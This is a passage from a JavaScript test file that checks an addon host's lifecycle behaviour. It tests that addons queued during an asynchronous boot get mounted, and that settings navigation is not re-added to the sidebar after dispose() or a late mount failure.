    doc: raceEnv.doc,
    win: raceEnv.win,
    profile: ANTIGRAVITY_REMOTE_WEB_PROFILE,
    kernel: raceKernel,
    remoteTransport: slowTransport,
    mountDrawer: false,
    mountFallbackDock: false,
  });
  const regRes = remoteBootstrapMod.registerAddon(
    {
      pluginMeta: {
        schemaVersion: 4,
        pluginId: 'late-queued-addon',
        displayName: 'Late Queued',
        version: '1.0.0',
        trustLevel: 'restricted',
        capabilities: ['renderer'],
      },
      entryKey: 'index.js',
      registerModules(defineJs) {
        defineJs('index.js', (module) => {
          module.exports = () => {
            lateAddonActivated = true;
          };
        });
      },
    },
    { win: raceEnv.win }
  );
  assert.equal(regRes.ok, true);
  assert.equal(regRes.queued, true);
  releaseHydrate();
  const raceBoot = await bootPromise;
  assert.equal(raceBoot.ok, true);
  assert.equal(lateAddonActivated, true, 'addon queued via registerAddon() during async boot must be drained and mounted');
  assert.equal(raceBoot.controller.getAddonStates().some((a) => a.pluginId === 'late-queued-addon' && a.status === 'active'), true);
  raceBoot.controller.dispose();

  // Post-dispose late mount failure and direct drawerUi.render()/setOpen() must never re-inject settings nav into #sidebar
  const dispEnv = makeMockRemoteDom();
  const sidebarEl = dispEnv.makeEl('div');
  sidebarEl.setAttribute('id', 'sidebar');
  const navRow = dispEnv.makeEl('div');
  const existingNavBtn = dispEnv.makeEl('button');
  existingNavBtn.textContent = 'General';
  navRow.appendChild(existingNavBtn);
  sidebarEl.appendChild(navRow);
  dispEnv.doc.body.appendChild(sidebarEl);
  let rejectLateBundle;
  const dispKernel = createRendererKernel(dispEnv.doc, dispEnv.win);
  const dispProfile = {
    ...ANTIGRAVITY_REMOTE_WEB_PROFILE,
    settingsUi: {
      entryHostSelector: '#sidebar',
      sidebarSelector: '#sidebar',
      navItemSelector: 'button',
      navLabel: { en: 'Addon Manager', ko: '애드온 관리' },
    },
  };
  const dispBoot = await remoteBootstrapMod.bootRemoteWebHost({
    doc: dispEnv.doc,
    win: dispEnv.win,
    profile: dispProfile,
    kernel: dispKernel,
    mountDrawer: true,
    mountFallbackDock: false,
  });
  assert.equal(dispBoot.ok, true);
  assert.equal(sidebarEl.querySelectorAll('[data-rah-settings-nav="1"]').length, 1);
  const inFlightMount = dispBoot.controller.mountAddon({
    pluginMeta: {
      schemaVersion: 4,
      pluginId: 'late-fail-addon',
      displayName: 'Late Fail',
      version: '1.0.0',
      trustLevel: 'restricted',
      capabilities: ['renderer'],
    },
    entryKey: 'late-fail.js',
    registerModules(defineJs) {
      defineJs('late-fail.js', (module) => {
        module.exports = () =>
          new Promise((_resolve, reject) => {
            rejectLateBundle = reject;
          });
      });
    },
  });
  await waitForCondition(() => typeof rejectLateBundle === 'function');
  dispBoot.controller.dispose();
  assert.equal(sidebarEl.querySelectorAll('[data-rah-settings-nav="1"]').length, 0);
  rejectLateBundle(new Error('LATE_FAILURE_AFTER_DISPOSE'));
  const lateRes = await inFlightMount;
  assert.equal(lateRes.ok, false);
  assert.equal(lateRes.reason, 'ERR_REMOTE_HOST_DISPOSED');
  assert.equal(
    sidebarEl.querySelectorAll('[data-rah-settings-nav="1"]').length,
    0,
    'late mount failure after dispose() must not re-inject settings nav into #sidebar'
  );
  dispBoot.controller.drawerUi.render();
  dispBoot.controller.drawerUi.setOpen(true);
  assert.equal(sidebarEl.querySelectorAll('[data-rah-settings-nav="1"]').length, 0);
});
